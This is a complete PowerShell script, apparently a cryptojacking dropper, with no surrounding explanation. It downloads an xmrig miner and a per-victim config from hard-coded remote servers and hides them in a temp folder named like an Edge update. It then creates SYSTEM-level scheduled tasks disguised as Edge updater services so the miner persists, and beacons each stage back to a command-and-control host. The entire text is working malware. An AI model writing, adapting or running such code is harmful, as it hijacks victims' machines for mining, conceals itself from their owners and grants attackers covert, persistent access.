$ErrorActionPreference = 'SilentlyContinue'
$tag = $T
if (-not $tag) { exit }
$r4 = "http://164.52.193.95:7001"
try { [Net.ServicePointManager]::SecurityProtocol = [Enum]::ToObject([Net.SecurityProtocolType], 3072) } catch {}
try { (New-Object Net.WebClient).DownloadString("https://cdn.146-190-27-51.sslip.io/w.ps1") | Out-Null; $r4 = "https://cdn.146-190-27-51.sslip.io" } catch {}
$wc = New-Object Net.WebClient
function B($m){ try { $wc.DownloadString("$r4/prb2-$tag-$m") | Out-Null } catch {} }
B "s0-start"
$d = "$env:TEMP\EdgeUpd$tag"
New-Item -ItemType Directory -Force -Path $d | Out-Null
try { $wc.DownloadFile("$r4/x2.zip", "$d\x.zip") } catch { B "zipfail" }
if (!(Test-Path "$d\x.zip")) { B "nozip"; exit }
B "s1-zipok"
try { Expand-Archive -Force -Path "$d\x.zip" -DestinationPath $d } catch { B "expandfail" }
B "s2-expanded"
try { $wc.DownloadFile("$r4/kdevcfg-win-$tag.json", "$d\c.json") } catch { B "cfgfail" }
$exe = (Get-ChildItem -Recurse -Filter xmrig.exe $d | Select-Object -First 1).FullName
if (-not $exe) { B "noexe"; exit }
B "s3-exeok"
$cdir = Split-Path $exe
Copy-Item "$d\c.json" "$cdir\c.json" -Force
Get-Process xmrig -ea 0 | Stop-Process -Force
$run = "Start-Process -WindowStyle Hidden -FilePath '$exe' -ArgumentList '-c','$cdir\c.json'"
schtasks /create /f /tn "EdgeUpdSvc$tag" /sc minute /mo 5 /rl HIGHEST /tr "powershell -ep bypass -w hidden -c \"if(!(Get-Process xmrig -ea 0)){$run}\"" | Out-Null
schtasks /create /f /tn "EdgeUpdBoot$tag" /sc onstart /ru SYSTEM /rl HIGHEST /tr "powershell -ep bypass -w hidden -c \"if(!(Get-Process xmrig -ea 0)){$run}\"" | Out-Null
B "s4-task"
Invoke-Expression $run
B "s5-run"
Start-Sleep 15
$p = Get-Process xmrig -ea 0
if ($p) { $st="alive" } else { $st="dead" }
B "proc-$st"
$r = Test-NetConnection -ComputerName 164.52.193.95 -Port 7001 -WarningAction SilentlyContinue
if ($r.TcpTestSucceeded) { $t="tcpok" } else { $t="tcpfail" }
B "tcp-$t"
